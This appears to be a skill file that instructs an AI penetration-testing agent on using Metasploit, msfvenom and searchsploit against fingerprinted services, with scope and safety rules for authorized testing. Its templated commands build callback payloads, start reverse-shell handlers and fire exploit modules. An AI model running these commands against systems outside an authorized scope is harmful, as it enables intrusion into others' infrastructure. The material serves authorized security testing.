---
name: metasploit
description: Metasploit Framework (msfconsole/msfvenom) and searchsploit — real exploit modules against a fingerprinted service/CVE, not proof-of-concept scripts. Use once a version is fingerprinted and a matching module exists.
---

# Metasploit Framework & searchsploit

Official docs:
- https://docs.metasploit.com/
- https://www.exploit-db.com/searchsploit

These are **real exploit modules against infrastructure and network services** (outdated server
software, exposed daemons, misconfigured services) — not web-app PoC scripts. Reach for them only
after a service/version has been fingerprinted (`nmap -sV`, `httpx`, banner grabs, or source-aware
version pins) and only against a target this scan is authorized to touch (a `code` target's own
sandbox network, or a `url` target the operator confirmed they own — see the threat model). Never run
an exploit module against a host outside the scan's own targets, even if it is reachable from inside
the sandbox.

## Lookup first: searchsploit

Always check for a known exploit before reaching for Metasploit's own search (faster, no DB needed):

```bash
searchsploit <product> <version>
searchsploit -j <product> <version>      # JSON output, easier to parse
searchsploit -m <EDB-ID>                 # copy a matching PoC/exploit source locally to inspect
searchsploit -u                          # refresh the local Exploit-DB mirror (best-effort; offline sandboxes fall back to the shipped copy)
```

Cross-check with ProjectDiscovery's CVE database (already used elsewhere in recon) for the same
product/version:

```bash
vulnx search "<product> <version>"
```

## msfconsole is interactive — never pipe a one-shot command into it

`msfconsole` is a REPL. `exec_command` runs non-interactively by default, so a plain
`msfconsole -x "..."` call can hang waiting on a prompt it never gets. Two safe patterns:

**Preferred — resource script, fully non-interactive:**

```bash
cat > /tmp/msf.rc <<'EOF'
use exploit/<path/to/module>
set RHOSTS <target>
set RPORT <port>
set PAYLOAD <payload>
set LHOST <callback_ip>
set LPORT <callback_port>
check
run
EOF
msfconsole -q -r /tmp/msf.rc -x "exit -y"
```

`check` first — it validates the target is vulnerable without firing the exploit, and many modules
support it. Always run `check` before `run` unless the module has no check (`msf> ?` inside a module,
or just read the module's `check` method support in `info`).

**Interactive fallback (only if a resource script won't do — e.g. a multi-stage session you need to
drive live):**

```text
exec_command(cmd="msfconsole -q", tty=true)
write_stdin(session_id=<id>, chars="use exploit/...\n")
write_stdin(session_id=<id>, chars="set RHOSTS ...\n")
write_stdin(session_id=<id>, chars="check\n")
write_stdin(session_id=<id>, chars="run\n")
```

## msfvenom (payload generation) is a normal non-interactive CLI

```bash
msfvenom -p <payload> LHOST=<ip> LPORT=<port> -f <format> -o /tmp/payload.<ext>
```

Use this to build the payload a module needs, or a standalone artifact for an upload/RCE chain found
elsewhere (e.g. an insecure file upload finding from `insecure_file_uploads` that accepts arbitrary
binaries).

## Listeners

A module that gets a shell needs a handler running first. Start it as a background resource script, or
`use exploit/multi/handler` the same way as any other exploit module (`set PAYLOAD`, `set LHOST`,
`set LPORT`, `exploit -j` to background it), then run the exploit against the target.

## Safety and scope

- **`check` before `run`.** Confirm the module reports the target as vulnerable before firing it.
- **In-sandbox / owned infrastructure only.** Code-target scans run on an isolated network with no
  route out; URL-target scans reach only the public internet and only once the operator has confirmed
  ownership. Both are the module's blast radius — never pivot an exploit's access into scanning or
  touching anything outside the scan's own targets.
- **Exploit modules can crash or corrupt the service they hit**, unlike a PoC script that just proves
  reachability. On a target you cannot afford to crash, prefer `check` alone (which proves the
  vulnerability without firing the payload) and report it as confirmed-but-not-exploited, noting why.
- **No destructive payloads** (`cmd/unix/reboot` and similar) and no ransomware-style post-exploitation
  (encrypting, wiping, or exfiltrating bulk data) — the point is proving impact, not causing it. A shell
  or a command run that demonstrates the impact (`id`, `whoami`, reading one sentinel file) is enough.
- **Credentials and session tokens obtained via a module** are findings, not souvenirs — quote only what
  is needed as evidence in the report, same as any other credential-handling finding.
- Report every confirmed module exploitation the same way as any other finding:
  `create_vulnerability_report` with the module used, the `check`/`run` output as evidence, and the
  real impact obtained (not just "module fired successfully").

## Related tools in this sandbox

- `nikto -h <url>` — fast web-server misconfiguration/known-vuln scan, useful alongside `nuclei` before
  deciding whether a deeper manual or Metasploit pass is worth the time.
- `dalfox url <url>` / `dalfox file <urls.txt>` — focused XSS parameter scanner, faster than a manual
  pass for large parameter sets; pairs with the `xss` vulnerability skill for confirming/escalating a hit.
